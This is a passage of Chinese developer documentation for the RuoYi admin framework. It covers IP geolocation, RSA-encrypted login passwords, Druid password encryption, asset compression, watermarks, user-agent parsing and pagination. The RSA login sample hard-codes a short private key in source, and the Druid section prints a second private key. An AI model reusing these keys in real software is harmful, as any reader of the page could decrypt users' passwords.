 log.info("bean [{}]", config);
 log.info("bean [{}]", searcher);
 }
 catch (Exception e)
 {
 log.error("init ip region error:{}", e);
 }
 }

 /**
 * 解析IP
 *
 * @param ip
 * @return
 */
 public static String getRegion(String ip)
 {
 try
 {
 // db
 if (searcher == null || StringUtils.isEmpty(ip))
 {
 log.error("DbSearcher is null");
 return StringUtils.EMPTY;
 }
 long startTime = System.currentTimeMillis();
 // 查询算法
 int algorithm = DbSearcher.MEMORY_ALGORITYM;
 Method method = null;
 switch (algorithm)
 {
 case DbSearcher.BTREE_ALGORITHM:
 method = searcher.getClass().getMethod("btreeSearch", String.class);
 break;
 case DbSearcher.BINARY_ALGORITHM:
 method = searcher.getClass().getMethod("binarySearch", String.class);
 break;
 case DbSearcher.MEMORY_ALGORITYM:
 method = searcher.getClass().getMethod("memorySearch", String.class);
 break;
 }

 DataBlock dataBlock = null;
 if (Util.isIpAddress(ip) == false)
 {
 log.warn("warning: Invalid ip address");
 }
 dataBlock = (DataBlock) method.invoke(searcher, ip);
 String result = dataBlock.getRegion();
 long endTime = System.currentTimeMillis();
 log.debug("region use time[{}] result[{}]", endTime - startTime, result);
 return result;

 }
 catch (Exception e)
 {
 log.error("error:{}", e);
 }
 return StringUtils.EMPTY;
 }

 }

3、修改`AddressUtils.java`

 package com.ruoyi.common.utils;

 import org.slf4j.Logger;
 import org.slf4j.LoggerFactory;
 import com.ruoyi.common.config.RuoYiConfig;

 /**
 * 获取地址类
 *
 * @author ruoyi
 */
 public class AddressUtils
 {
 private static final Logger log = LoggerFactory.getLogger(AddressUtils.class);

 // 未知地址
 public static final String UNKNOWN = "XX XX";

 public static String getRealAddressByIP(String ip)
 {
 String address = UNKNOWN;
 // 内网不查询
 if (IpUtils.internalIp(ip))
 {
 return "内网IP";
 }
 if (RuoYiConfig.isAddressEnabled())
 {
 try
 {
 String rspStr = RegionUtil.getRegion(ip);
 if (StringUtils.isEmpty(rspStr))
 {
 log.error("获取地理位置异常 {}", ip);
 return UNKNOWN;
 }
 String[] obj = rspStr.split("\\|");
 String region = obj[2];
 String city = obj[3];

 return String.format("%s %s", region, city);
 }
 catch (Exception e)
 {
 log.error("获取地理位置异常 {}", e);
 }
 }
 return address;
 }
 }

4、添加离线IP地址库插件

下载前端插件相关包和代码实现`ruoyi/集成ip2region离线地址定位.zip`

链接: https://pan.baidu.com/s/13JVC9jm-Dp9PfHdDDylLCQ 提取码: y9jt

5、添加离线IP地址库

在`src/main/resources`下新建`ip2region`复制文件`ip2region.db`到目录下。

## 集成jsencrypt实现密码加密传输方式

目前登录接口密码是明文传输，如果安全性有要求，可以调整成加密方式传输。参考如下

1、修改前端login.js对密码进行rsa加密。

 // 密钥对生成 http://web.chacuo.net/netrsakeypair

 const publicKey = 'MFwwDQYJKoZIhvcNAQEBBQADSwAwSAJBAKoR8mX0rGKLqzcWmOzbfj64K8ZIgOdH\n' +
 'nzkXSOVOZbFu/TJhZ7rFAN+eaGkl3C4buccQd/EjEsj9ir7ijT7h96MCAwEAAQ=='

 // 加密
 function encrypt(txt) {
 const encryptor = new JSEncrypt()
 encryptor.setPublicKey(publicKey) // 设置公钥
 return encryptor.encrypt(txt) // 对数据进行加密
 }

 $(function() {
 validateKickout();
 validateRule();
 $('.imgcode').click(function() {
 var url = ctx + "captcha/captchaImage?type=" + captchaType + "&s=" + Math.random();
 $(".imgcode").attr("src", url);
 });
 });

 $.validator.setDefaults({
 submitHandler: function() {
 login();
 }
 });

 function login() {
 $.modal.loading($("#btnSubmit").data("loading"));
 var username = $.common.trim($("input[name='username']").val());
 var password = $.common.trim($("input[name='password']").val());
 var validateCode = $("input[name='validateCode']").val();
 var rememberMe = $("input[name='rememberme']").is(':checked');
 $.ajax({
 type: "post",
 url: ctx + "login",
 data: {
 "username": username,
 "password": encrypt(password),
 "validateCode": validateCode,
 "rememberMe": rememberMe
 },
 success: function(r) {
 if (r.code == web_status.SUCCESS) {
 location.href = ctx + 'index';
 } else {
 	$.modal.closeLoading();
 	$('.imgcode').click();
 	$(".code").val("");
 	$.modal.msg(r.msg);
 }
 }
 });
 }

 function validateRule() {
 var icon = "<i class='fa fa-times-circle'></i> ";
 $("#signupForm").validate({
 rules: {
 username: {
 required: true
 },
 password: {
 required: true
 }
 },
 messages: {
 username: {
 required: icon + "请输入您的用户名",
 },
 password: {
 required: icon + "请输入您的密码",
 }
 }
 })
 }

 function validateKickout() {
 if (getParam("kickout") == 1) {
 layer.alert("<font color='red'>您已在别处登录，请您修改密码或重新登录</font>", {
 icon: 0,
 title: "系统提示"
 },
 function(index) {
 //关闭弹窗
 layer.close(index);
 if (top != self) {
 top.location = self.location;
 } else {
 var url = location.search;
 if (url) {
 var oldUrl = window.location.href;
 var newUrl = oldUrl.substring(0, oldUrl.indexOf('?'));
 self.location = newUrl;
 }
 }
 });
 }
 }

 function getParam(paramName) {
 var reg = new RegExp("(^|&)" + paramName + "=([^&]*)(&|$)");
 var r = window.location.search.substr(1).match(reg);
 if (r != null) return decodeURI(r[2]);
 return null;
 }

2、修改login.html文件，引入jsencrypt插件

 <script src="../static/js/jsencrypt.min.js" th:src="@{/js/jsencrypt.min.js}"></script>

3、工具类security包下添加RsaUtils.java，用于RSA加密解密。

 package com.ruoyi.common.utils.security;

 import org.apache.commons.codec.binary.Base64;
 import javax.crypto.Cipher;
 import java.security.*;
 import java.security.interfaces.RSAPrivateKey;
 import java.security.interfaces.RSAPublicKey;
 import java.security.spec.PKCS8EncodedKeySpec;
 import java.security.spec.X509EncodedKeySpec;

 /**
 * RSA加密解密
 *
 * @author ruoyi
 **/
 public class RsaUtils
 {
 // Rsa 私钥
 public static String privateKey = "MIIBVAIBADANBgkqhkiG9w0BAQEFAASCAT4wggE6AgEAAkEAqhHyZfSsYourNxaY"
 + "7Nt+PrgrxkiA50efORdI5U5lsW79MmFnusUA355oaSXcLhu5xxB38SMSyP2KvuKN"
 + "PuH3owIDAQABAkAfoiLyL+Z4lf4Myxk6xUDgLaWGximj20CUf+5BKKnlrK+Ed8gA"
 + "kM0HqoTt2UZwA5E2MzS4EI2gjfQhz5X28uqxAiEA3wNFxfrCZlSZHb0gn2zDpWow"
 + "cSxQAgiCstxGUoOqlW8CIQDDOerGKH5OmCJ4Z21v+F25WaHYPxCFMvwxpcw99Ecv"
 + "DQIgIdhDTIqD2jfYjPTY8Jj3EDGPbH2HHuffvflECt3Ek60CIQCFRlCkHpi7hthh"
 + "YhovyloRYsM+IS9h/0BzlEAuO0ktMQIgSPT3aFAgJYwKpqRYKlLDVcflZFCKY7u3" + "UP8iWi1Qw0Y=";

 /**
 * 私钥解密
 *
 * @param privateKeyString 私钥
 * @param text 待解密的文本
 * @return 解密后的文本
 */
 public static String decryptByPrivateKey(String text) throws Exception
 {
 return decryptByPrivateKey(privateKey, text);
 }

 /**
 * 公钥解密
 *
 * @param publicKeyString 公钥
 * @param text 待解密的信息
 * @return 解密后的文本
 */
 public static String decryptByPublicKey(String publicKeyString, String text) throws Exception
 {
 X509EncodedKeySpec x509EncodedKeySpec = new X509EncodedKeySpec(Base64.decodeBase64(publicKeyString));
 KeyFactory keyFactory = KeyFactory.getInstance("RSA");
 PublicKey publicKey = keyFactory.generatePublic(x509EncodedKeySpec);
 Cipher cipher = Cipher.getInstance("RSA");
 cipher.init(Cipher.DECRYPT_MODE, publicKey);
 byte[] result = cipher.doFinal(Base64.decodeBase64(text));
 return new String(result);
 }

 /**
 * 私钥加密
 *
 * @param privateKeyString 私钥
 * @param text 待加密的信息
 * @return 加密后的文本
 */
 public static String encryptByPrivateKey(String privateKeyString, String text) throws Exception
 {
 PKCS8EncodedKeySpec pkcs8EncodedKeySpec = new PKCS8EncodedKeySpec(Base64.decodeBase64(privateKeyString));
 KeyFactory keyFactory = KeyFactory.getInstance("RSA");
 PrivateKey privateKey = keyFactory.generatePrivate(pkcs8EncodedKeySpec);
 Cipher cipher = Cipher.getInstance("RSA");
 cipher.init(Cipher.ENCRYPT_MODE, privateKey);
 byte[] result = cipher.doFinal(text.getBytes());
 return Base64.encodeBase64String(result);
 }

 /**
 * 私钥解密
 *
 * @param privateKeyString 私钥
 * @param text 待解密的文本
 * @return 解密后的文本
 */
 public static String decryptByPrivateKey(String privateKeyString, String text) throws Exception
 {
 PKCS8EncodedKeySpec pkcs8EncodedKeySpec5 = new PKCS8EncodedKeySpec(Base64.decodeBase64(privateKeyString));
 KeyFactory keyFactory = KeyFactory.getInstance("RSA");
 PrivateKey privateKey = keyFactory.generatePrivate(pkcs8EncodedKeySpec5);
 Cipher cipher = Cipher.getInstance("RSA");
 cipher.init(Cipher.DECRYPT_MODE, privateKey);
 byte[] result = cipher.doFinal(Base64.decodeBase64(text));
 return new String(result);
 }

 /**
 * 公钥加密
 *
 * @param publicKeyString 公钥
 * @param text 待加密的文本
 * @return 加密后的文本
 */
 public static String encryptByPublicKey(String publicKeyString, String text) throws Exception
 {
 X509EncodedKeySpec x509EncodedKeySpec2 = new X509EncodedKeySpec(Base64.decodeBase64(publicKeyString));
 KeyFactory keyFactory = KeyFactory.getInstance("RSA");
 PublicKey publicKey = keyFactory.generatePublic(x509EncodedKeySpec2);
 Cipher cipher = Cipher.getInstance("RSA");
 cipher.init(Cipher.ENCRYPT_MODE, publicKey);
 byte[] result = cipher.doFinal(text.getBytes());
 return Base64.encodeBase64String(result);
 }

 /**
 * 构建RSA密钥对
 *
 * @return 生成后的公私钥信息
 */
 public static RsaKeyPair generateKeyPair() throws NoSuchAlgorithmException
 {
 KeyPairGenerator keyPairGenerator = KeyPairGenerator.getInstance("RSA");
 keyPairGenerator.initialize(1024);
 KeyPair keyPair = keyPairGenerator.generateKeyPair();
 RSAPublicKey rsaPublicKey = (RSAPublicKey) keyPair.getPublic();
 RSAPrivateKey rsaPrivateKey = (RSAPrivateKey) keyPair.getPrivate();
 String publicKeyString = Base64.encodeBase64String(rsaPublicKey.getEncoded());
 String privateKeyString = Base64.encodeBase64String(rsaPrivateKey.getEncoded());
 return new RsaKeyPair(publicKeyString, privateKeyString);
 }

 /**
 * RSA密钥对对象
 */
 public static class RsaKeyPair
 {
 private final String publicKey;
 private final String privateKey;

 public RsaKeyPair(String publicKey, String privateKey)
 {
 this.publicKey = publicKey;
 this.privateKey = privateKey;
 }

 public String getPublicKey()
 {
 return publicKey;
 }

 public String getPrivateKey()
 {
 return privateKey;
 }
 }
 }

4、登录方法SysLoginController.java，对密码进行rsa解密。

 @Controller
 public class SysLoginController extends BaseController
 {
 @PostMapping("/login")
 @ResponseBody
 public AjaxResult ajaxLogin(String username, String password, Boolean rememberMe)
 {
 try
 {
 UsernamePasswordToken token = new UsernamePasswordToken(username, RsaUtils.decryptByPrivateKey(password), rememberMe);
 Subject subject = SecurityUtils.getSubject();
 subject.login(token);
 return success();
 }
 catch (Exception e)
 {
 String msg = "用户或密码错误";
 if (StringUtils.isNotEmpty(e.getMessage()))
 {
 msg = e.getMessage();
 }
 return error(msg);
 }
 }
 }

4、测试访问验证

访问 http://localhost/login 登录页面。提交时检查密码是否为加密传输，且后台也能正常解密。

下载前端插件相关包和代码实现`ruoyi/集成jsencrypt实现密码加密传输方式.zip`

链接: https://pan.baidu.com/s/13JVC9jm-Dp9PfHdDDylLCQ 提取码: y9jt

## 集成druid实现数据库密码加密功能

数据库密码直接写在配置中，对运维安全来说，是一个很大的挑战。可以使用`Druid`为此提供一种数据库密码加密的手段`ConfigFilter`。项目已经集成`druid`所以只需按要求配置即可。

1、执行命令加密数据库密码

 java -cp druid-1.2.4.jar com.alibaba.druid.filter.config.ConfigTools password

`password`输入你的数据库密码，输出的是加密后的结果。

 privateKey:MIIBVAIBADANBgkqhkiG9w0BAQEFAASCAT4wggE6AgEAAkEAuLMVAFmcew+mPfVnzI6utEvhHWO2s6e4R1bVW3a9IpH+pEypeNV6KtZ/w9PuysPfdPxW5fN3BmnKFZUAIMvWhQIDAQABAkA6rnsfr1juKFyzFsMx1KthETKmucWUctczoz0KYEFbN+joNsd/ApQqsS/2MVG1QWbDJLUsSLWkchvRbtiqOlVJAiEA6KmgVeLR2qUU9gv6DJfuWk4Ol1M9GJnTamgyDttsSGcCIQDLOdjcht29s954vApG1fiPTP/kMvZ5aLrccw1lEuEGMwIhAKoe3c3u++MTsi/2se9jaDU/vguIIbRLRfsYFQIoDxUhAiAnCm/cvZPvk5RTgVxAC276qIIoJpou7K2pF/kkx6Gu/QIgKUVFiM8GVZkOWZC+nUm3UIfpGjrKXjvGrlHNvt89uBA=
 publicKey:MFwwDQYJKoZIhvcNAQEBBQADSwAwSAJBALizFQBZnHsPpj31Z8yOrrRL4R1jtrOnuEdW1Vt2vSKR/qRMqXjVeirWf8PT7srD33T8VuXzdwZpyhWVACDL1oUCAwEAAQ==
 password:gkYlljNHKe0/4z7bbJxD7v/txWJIFbiGWwsIPo176Q7fG0UjcSizNxuRUI2ll27ZPQf2ekiHFptus2/Rc4cmvA==

2、配置数据源，提示`Druid`数据源需要对数据库密码进行解密。

# 是否配置加密

 enabled: true
 stat:
 enabled: true

## 集成yuicompressor实现(CSS/JS压缩)

在`Maven`打包的时候可以使用`YUI Compressor`（压缩CSS/JS）文件，使用`yuicompressor-maven-plugin`插件进行压缩后会减小体积，提高请求速度。

在`pom.xml`文件中增加该插件的定义，示例如下：

 <build>
 	<plugins>

 		<plugin>
 			<groupId>net.alchim31.maven</groupId>
 			<artifactId>yuicompressor-maven-plugin</artifactId>
 			<version>1.5.1</version>
 			<executions>
 				<execution>
 					<phase>prepare-package</phase>
 					<goals>
 						<goal>compress</goal>
 					</goals>
 				</execution>
 			</executions>
 			<configuration>

 				<encoding>UTF-8</encoding>

 				<jswarn>false</jswarn>

 				<nosuffix>true</nosuffix>

 				<linebreakpos>50000</linebreakpos>

 				<sourceDirectory>src/main/resources/static</sourceDirectory>

 				<force>true</force>
 				<includes>
 					<include>**/*.js</include>
 					<include>**/*.css</include>
 				</includes>
 				<excludes>
 					<exclude>**/*.min.js</exclude>
 					<exclude>**/*.min.css</exclude>
 					<exclude>**/fileinput.js</exclude>
 					<exclude>**/bootstrap-treetable.js</exclude>
 				</excludes>
 			</configuration>
 		</plugin>
 	</plugins>
 </build>

## 集成watermark实现页面添加水印

在网站浏览中，常常需要网页水印，以便防止用户截图或录屏暴露敏感信息后，方便追踪用户来源。

1、在`ry-ui.js`文件通用方法中增加`watermark`方法，示例如下：

 // 为网页添加文字水印
 watermark: function(settings) {
 	// 默认设置
 	var defaultSettings = {
 		watermark_txt: "text",
 		watermark_x: 20,
 		// 水印起始位置x轴坐标
 		watermark_y: 20,
 		// 水印起始位置Y轴坐标
 		watermark_rows: 100,
 		// 水印行数
 		watermark_cols: 20,
 		// 水印列数
 		watermark_x_space: 10,
 		// 水印x轴间隔
 		watermark_y_space: 10,
 		// 水印y轴间隔
 		watermark_color: '#aaa',
 		// 水印字体颜色
 		watermark_alpha: 0.3,
 		// 水印透明度
 		watermark_fontsize: '15px',
 		// 水印字体大小
 		watermark_font: '微软雅黑',
 		// 水印字体
 		watermark_width: 150,
 		// 水印宽度
 		watermark_height: 80,
 		// 水印长度
 		watermark_angle: 15 // 水印倾斜度数
 	};
 	// 采用配置项替换默认值，作用类似jquery.extend
 	if (arguments.length === 1 && typeof arguments[0] === "object") {
 		var src = arguments[0] || {};
 		for (key in src) {
 			if (src[key] && defaultSettings[key] && src[key] === defaultSettings[key]) continue;
 			else if (src[key]) defaultSettings[key] = src[key];
 		}
 	}

 	var oTemp = document.createDocumentFragment();

 	// 获取页面最大宽度
 	var page_width = Math.max(document.body.scrollWidth, document.body.clientWidth);
 	var cutWidth = page_width * 0.0150;
 	page_width = page_width - cutWidth;
 	// 获取页面最大高度
 	var page_height = Math.max(document.body.scrollHeight - 80, document.body.clientHeight - 40);
 	// var page_height = document.body.scrollHeight+document.body.scrollTop;
 	// 如果将水印列数设置为0，或水印列数设置过大，超过页面最大宽度，则重新计算水印列数和水印x轴间隔
 	if (defaultSettings.watermark_cols == 0 || (parseInt(defaultSettings.watermark_x + defaultSettings.watermark_width * defaultSettings.watermark_cols + defaultSettings.watermark_x_space * (defaultSettings.watermark_cols - 1)) > page_width)) {
 		defaultSettings.watermark_cols = parseInt((page_width - defaultSettings.watermark_x + defaultSettings.watermark_x_space) / (defaultSettings.watermark_width + defaultSettings.watermark_x_space));
 		defaultSettings.watermark_x_space = parseInt((page_width - defaultSettings.watermark_x - defaultSettings.watermark_width * defaultSettings.watermark_cols) / (defaultSettings.watermark_cols - 1));
 	}
 	// 如果将水印行数设置为0，或水印行数设置过大，超过页面最大长度，则重新计算水印行数和水印y轴间隔
 	if (defaultSettings.watermark_rows == 0 || (parseInt(defaultSettings.watermark_y + defaultSettings.watermark_height * defaultSettings.watermark_rows + defaultSettings.watermark_y_space * (defaultSettings.watermark_rows - 1)) > page_height)) {
 		defaultSettings.watermark_rows = parseInt((defaultSettings.watermark_y_space + page_height - defaultSettings.watermark_y) / (defaultSettings.watermark_height + defaultSettings.watermark_y_space));
 		defaultSettings.watermark_y_space = parseInt(((page_height - defaultSettings.watermark_y) - defaultSettings.watermark_height * defaultSettings.watermark_rows) / (defaultSettings.watermark_rows - 1));
 	}
 	var x;
 	var y;
 	for (var i = 0; i < defaultSettings.watermark_rows; i++) {
 		y = defaultSettings.watermark_y + (defaultSettings.watermark_y_space + defaultSettings.watermark_height) * i;
 		for (var j = 0; j < defaultSettings.watermark_cols; j++) {
 			x = defaultSettings.watermark_x + (defaultSettings.watermark_width + defaultSettings.watermark_x_space) * j;
 			var mask_div = document.createElement('div');
 			mask_div.id = 'mask_div' + i + j;
 			mask_div.className = 'mask_div';
 			mask_div.appendChild(document.createTextNode(defaultSettings.watermark_txt));
 			// 设置水印div倾斜显示
 			mask_div.style.webkitTransform = "rotate(-" + defaultSettings.watermark_angle + "deg)";
 			mask_div.style.MozTransform = "rotate(-" + defaultSettings.watermark_angle + "deg)";
 			mask_div.style.msTransform = "rotate(-" + defaultSettings.watermark_angle + "deg)";
 			mask_div.style.OTransform = "rotate(-" + defaultSettings.watermark_angle + "deg)";
 			mask_div.style.transform = "rotate(-" + defaultSettings.watermark_angle + "deg)";
 			mask_div.style.visibility = "";
 			mask_div.style.position = "fixed";
 			mask_div.style.left = x + 'px';
 			mask_div.style.top = y + 'px';
 			mask_div.style.overflow = "hidden";
 			mask_div.style.zIndex = "19920219";
 			mask_div.style.pointerEvents = 'none'; // pointer-events:none 让水印不遮挡页面的点击事件
 			// mask_div.style.border="solid #eee 1px";
 			mask_div.style.opacity = defaultSettings.watermark_alpha;
 			mask_div.style.fontSize = defaultSettings.watermark_fontsize;
 			mask_div.style.fontFamily = defaultSettings.watermark_font;
 			mask_div.style.color = defaultSettings.watermark_color;
 			mask_div.style.textAlign = "center";
 			mask_div.style.width = defaultSettings.watermark_width + 'px';
 			mask_div.style.height = defaultSettings.watermark_height + 'px';
 			mask_div.style.display = "block";
 			// 交叉网格显示
 			if ((i % 2 == 0) && (j % 2 == 0)) {
 				oTemp.appendChild(mask_div);
 			}
 			if ((i % 2 == 1) && (j % 2 == 1)) {
 				oTemp.appendChild(mask_div);
 			}
 		};
 	};
 	document.body.appendChild(oTemp);
 },

2、在`index.html`、`index-topnav.html`文件调用`watermark`方法，示例如下：

 $(function() {
 	var loginName = [[${@permission.getPrincipalProperty('loginName')}]];
 	$.common.watermark({ "watermark_txt": loginName + "水印" })
 });

3、访问页面，检查页面水印是否显示。

## 集成browscap读取浏览器用户代理

由于项目使用的`UserAgentUtils`早在18年就停止维护了，对于目前市面上的新版本浏览器及系统没有进行区分，所以可以选择更换为`browscap-java`，但是`browscap-java`有一个缺点就是`首次加载会很慢`，大概`10秒`左右，根据机器的性能决定。 因为这个原因所以项目目前没有采纳，等待后续在看`browscap-java`有没有对这个进行算法优化，如果觉得不是什么大问题可以参考如下流程进行升级，如果发现有更好的其他插件也可以反馈给我。

1、修改`pom.xml`，将`bitwalker`替换成`browscap-java`

 <browscap.version>1.3.12</browscap.version>

 <dependency>
 	<groupId>com.blueconic</groupId>
 	<artifactId>browscap-java</artifactId>
 	<version>${browscap.version}</version>
 </dependency>

2、`ruoyi-framework/pom.xml`删除`bitwalker`

3、`ruoyi-common/pom.xml`新增`browscap-java`

 <dependency>
 	<groupId>com.blueconic</groupId>
 	<artifactId>browscap-java</artifactId>
 </dependency>

4、新增用户代理解析类`UserAgent.java`

 package com.ruoyi.common.utils.http;

 import org.slf4j.Logger;
 import org.slf4j.LoggerFactory;
 import com.blueconic.browscap.Capabilities;
 import com.blueconic.browscap.UserAgentParser;
 import com.blueconic.browscap.UserAgentService;
 import com.ruoyi.common.utils.AddressUtils;

 /**
 * 浏览器用户代理解析
 *
 * @author ruoyi
 */
 public class UserAgent
 {
 private static final Logger log = LoggerFactory.getLogger(AddressUtils.class);

 /** 浏览器 */
 public String browser = "";

 /** 操作系统 */
 public String operatingSystem = "";

 /** 解析器 */
 private static UserAgentParser parser = null;

 static
 {
 try
 {
 parser = new UserAgentService().loadParser();
 }
 catch (Exception e)
 {
 log.error("获取用户代理异常 {}", e);
 }
 }

 public UserAgent(String userAgentString)
 {
 if (parser != null)
 {
 String userAgentLowercaseString = userAgentString == null ? null : userAgentString.toLowerCase();
 Capabilities capabilities = parser.parse(userAgentLowercaseString);
 this.browser = String.format("%s %s", capabilities.getBrowser(), capabilities.getBrowserMajorVersion());
 this.operatingSystem = capabilities.getPlatform();
 }
 }

 public static UserAgent parseUserAgentString(String userAgentString)
 {
 return new UserAgent(userAgentString);
 }

 public String getBrowser()
 {
 return browser;
 }

 public String getOperatingSystem()
 {
 return operatingSystem;
 }
 }

5、`AsyncFactory`、`OnlineSessionFactory`修改`UserAgent`包路径并修改获取方法。

 // bitwalker 获取浏览器/操作系统方法
 String os = userAgent.getOperatingSystem().getName();
 String browser = userAgent.getBrowser().getName();

 // ======== 修改为 ========

 // browscap-java 获取浏览器/操作系统方法
 String os = userAgent.getOperatingSystem();
 String browser = userAgent.getBrowser();

---

## 视频教程

## **视频教程**

若依框架系列视频教程（[RuoYi](https://gitee.com/y_project/RuoYi)前端不分离版本）。捐赠199元即可获得。

1、视频教程（共106节）
2、赠送开发文档源码
3、视频配套演示代码
4、购买后永久有效，课程不定时更新。

PS: 教程内容只是对已有的代码进行讲解，不是从0开始搭建。请知悉~

如需RuoYi-Vue前后端分离版本教程 [点这里](http://doc.ruoyi.vip/ruoyi-vue/document/spjc.html#视频教程)
如需RuoYi-Cloud微服务版本版本教程 [点这里](http://doc.ruoyi.vip/ruoyi-cloud/document/spjc.html#视频教程)

付款后联系群主QQ：[1429080](http://wpa.qq.com/msgrd?v=3&uin=1429080&site=qq&menu=yes)。

!

提示

您也可以选择使用微信或支付宝捐赠支持 [朕要捐赠支持](../other/donate.html#捐赠支持)

提示

腾讯QQ有时会收不到好友申请验证，联系不上参考如下解决方案
1、发送临时消息：[点我发送](http://wpa.qq.com/msgrd?v=3&uin=1429080&site=qq&menu=yes)
2、发送邮件给我1429080@qq.com（附上QQ号码，我联系你）

 教程内容
 ├── 1 项目概述
 ├── 2 环境部署
 ├── 3 war包部署到tomcat
 ├── 4 文件结构介绍
 ├── 5 配置文件介绍
 ├── 6 SpringBoot简介
 ├── 7 服务器配置
 ├── 8 多环境使用
 ├── 9 配置文件获取
 ├── 10 自定义资源映射
 ├── 11 缓存使用
 ├── 12 异步调用
 ├── 13 定时任务
 ├── 14 热部署
 ├── 15 Shiro简介
 ├── 16 登录实现
 ├── 17 退出实现
 ├── 18 记住我实现
 ├── 19 验证码实现
 ├── 20 权限控制实现
 ├── 21 会话实现
 ├── 22 Thymeleaf简介
 ├── 23 对象使用
 ├── 24 常用语法
 ├── 25 模板片段
 ├── 26 内联语法
 ├── 27 调用后台
 ├── 28 自定义标签
 ├── 29 自定义内置对象
 ├── 30 封装组件简介
 ├── 31 表格
 ├── 32 表格树
 ├── 33 表单
 ├── 34 弹出层
 ├── 35 操作处理
 ├── 36 校验
 ├── 37 树插件
 ├── 38 通用方法
 ├── 39 导入导出
 ├── 40 分页实现
 ├── 41 上传下载（旧版）
 ├── 42 上传下载（新版）
 ├── 43 事务管理
 ├── 44 异常处理
 ├── 45 操作日志
 ├── 46 日志配置
 ├── 47 登录日志
 ├── 48 数据权限
 ├── 49 多数据源
 ├── 50 代码生成（旧版）
 ├── 51 代码生成使用详解（新版）
 ├── 52 代码生成实现详解（新版）
 ├── 53 定时任务
 ├── 54 国际化支持
 ├── 55 字典介绍
 ├── 56 字典实现
 ├── 57 系统参数
 ├── 58 Swagger2
 ├── 59 XSS脚本过滤
 ├── 60 开发文档介绍&部署（旧版）
 ├── 61 开发文档介绍&部署（新版）
 ├── 62 新建自己的模块
 ├── 63 开发自己的业务
 ├── 64 4.0更新介绍
 ├── 65 4.1-1更新介绍
 ├── 66 4.1-2更新介绍
 ├── 67 4.2更新介绍
 ├── 68 代码生成主子表详解
 ├── 69 4.3更新介绍
 ├── 70 4.3.1更新介绍
 ├── 71 4.4-1更新介绍
 ├── 72 4.4-2更新介绍
 ├── 73 弹窗功能
 ├── 74 新增功能
 ├── 75 修改功能
 ├── 76 删除功能
 ├── 77 批量删除
 ├── 78 查看详情
 ├── 79 搜索功能
 ├── 80 导入功能
 ├── 81 下载模板
 ├── 82 导出功能
 ├── 83 提交功能
 ├── 84 4.5-1更新介绍
 ├── 85 4.5-2更新介绍
 ├── 86 4.5.1更新介绍
 ├── 87 4.6.0更新介绍
 ├── 88 表单校验规则
 ├── 89 实现滑动验证码
 ├── 90 实现Redis集群会话管理
 ├── 91 实现Jwt实现登录授权访问
 ├── 92 实现ueditor富文本编辑器
 ├── 93 实现登录密码加密传输方式
 ├── 94 实现第三方授权登录
 ├── 95 实现单点登录认证
 ├── 96 4.6.1更新介绍
 ├── 97 实现yuicompressor进行(CSS/JS压缩)
 ├── 98 使用docker实现一键部署
 ├── 99 4.6.2更新介绍
 ├── 100 实现websocket通信
 ├── 101 4.7.0更新介绍
 ├── 102 4.7.1更新介绍
 ├── 103 4.7.2更新介绍
 ├── 104 4.7.3更新介绍
 ├── 105 实现网页添加水印
 ├── 106 4.7.4更新介绍

---

## 后台手册

## 分页实现

 * 前端采用基于`bootstrap`的轻量级表格插件[bootstrap-table](https://github.com/wenzhixin/bootstrap-table)
 * 后端采用基于`mybatis`的轻量级分页插件[pageHelper](https://github.com/pagehelper/Mybatis-PageHelper)

提示

前后端分页实现流程

### 前端调用实现

 var options = {
 	url: prefix + "/list",
 	columns: [{
 		field: 'id',
 		title: '主键'
 	},
 	{
 		field: 'name',
 		title: '名称'
 	}]
 };
 $.table.init(options);

> 自定义查询条件参数（特殊情况提前设置查询条件下使用）

 var options = {
 	url: prefix + "/list",
 	queryParams: queryParams,
 	columns: [{
 		field: 'id',
 		title: '主键'
 	},
 	{
 		field: 'name',
 		title: '名称'
 	}]
 };
 $.table.init(options);

 function queryParams(params) {
 	var search = $.table.queryParams(params);
 	search.userName = $("#userName").val();
 	return search;
 }

### 后台逻辑实现

 @PostMapping("/list")
 @ResponseBody
 public TableDataInfo list(User user)
 {
 startPage(); // 此方法配合前端完成自动分页
 List<User> list = userService.selectUserList(user);
 return getDataTable(list);
 }

 * 常见坑点1：`selectPostById`莫名其妙的分页。例如下面这段代码

 startPage();
 List<User> list;
 if(user != null){
 list = userService.selectUserList(user);
 } else {
 list = new ArrayList<User>();
 }
 Post post = postService.selectPostById(1L);
 return getDataTable(list);

原因分析：这种情况下由于`user`存在`null`的情况，就会导致`pageHelper`生产了一个分页参数，但是没有被消费，这个参数就会一直保留在这个线程上。 当这个线程再次被使用时，就可能导致不该分页的方法去消费这个分页参数，这就产生了莫名其妙的分页。
上面这个代码，应该写成下面这个样子才能保证安全。

 List<User> list;
 if(user != null){
 	startPage();
 	list = userService.selectUserList(user);
 } else {
 	list = new ArrayList<User>();
 }
 Post post = postService.selectPostById(1L);
 return getDataTable(list);

 * 常见坑点2：添加了`startPage`方法。也没有正常分页。例如下面这段代码

 startPage();
 Post post = postService.selectPostById(1L);
 List<User> list = userService.selectUserList(user);
 return getDataTable(list);

原因分析：只对该语句以后的第一个查询`（Select）`语句得到的数据进行分页。
上面这个代码，应该写成下面这个样子才能正常分页。

 Post post = postService.selectPostById(1L);
 startPage();
 List<User> list = userService.selectUserList(user);
 return getDataTable(list);

注意

如果改为其他数据库需修改配置`application.yml`文件中的属性`helperDialect=你的数据库`

## 导入导出

在实际开发中经常需要使用导入导出功能来加快数据的操作。在项目中可以使用注解来完成此项功能。 在需要被导入导出的实体类属性添加`@Excel`注解，目前支持参数如下：

### 注解参数说明

参数 | 类型 | 默认值 | 描述
---|---|---|---
sort | int | Integer.MAX_VALUE | 导出时在excel中排序，值越小越靠前
name | String | 空 | 导出到Excel中的名字
dateFormat | String | 空 | 日期格式, 如: yyyy-MM-dd
dictType | String | 空 | 如果是字典类型，请设置字典的type值 (如: sys_user_sex)
readConverterExp | String | 空 | 读取内容转表达式 (如: 0=男,1=女,2=未知)
separator | String | , | 分隔符，读取字符串组内容
scale | int | -1 | BigDecimal 精度 默认:-1(默认不开启BigDecimal格式化)
roundingMode | int | BigDecimal.ROUND_HALF_EVEN | BigDecimal 舍入规则 默认:BigDecimal.ROUND_HALF_EVEN
celltype | Enum | Type.STRING | 导出类型（0数字 1字符串 2图片）
height | String | 14 | 导出时在excel中每个列的高度 单位为字符
width | String | 16 | 导出时在excel中每个列的宽 单位为字符
suffix | String | 空 | 文字后缀,如% 90 变成90%
defaultValue | String | 空 | 当值为空时,字段的默认值
prompt | String | 空 | 提示信息
combo | String | Null | 设置只能选择不能输入的列内容
headerBackgroundColor | Enum | IndexedColors.GREY_50_PERCENT | 导出列头背景色IndexedColors.XXXX
